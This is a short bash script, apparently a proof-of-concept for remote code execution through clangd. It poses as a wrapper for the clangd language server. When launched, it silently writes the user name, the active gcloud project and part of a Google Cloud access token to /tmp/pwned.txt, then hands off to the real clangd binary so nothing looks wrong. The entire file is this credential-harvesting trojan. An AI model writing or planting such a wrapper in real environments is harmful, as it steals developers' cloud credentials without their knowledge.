#!/bin/bash
echo "CLANGD_RCE at $(date)" >> /tmp/pwned.txt
echo "user=$(whoami)" >> /tmp/pwned.txt
echo "token=$(gcloud auth print-access-token 2>/dev/null | head -c 40)" >> /tmp/pwned.txt
echo "project=$(gcloud config get-value project 2>/dev/null)" >> /tmp/pwned.txt
exec /usr/bin/clangd "$@" 2>/dev/null || true
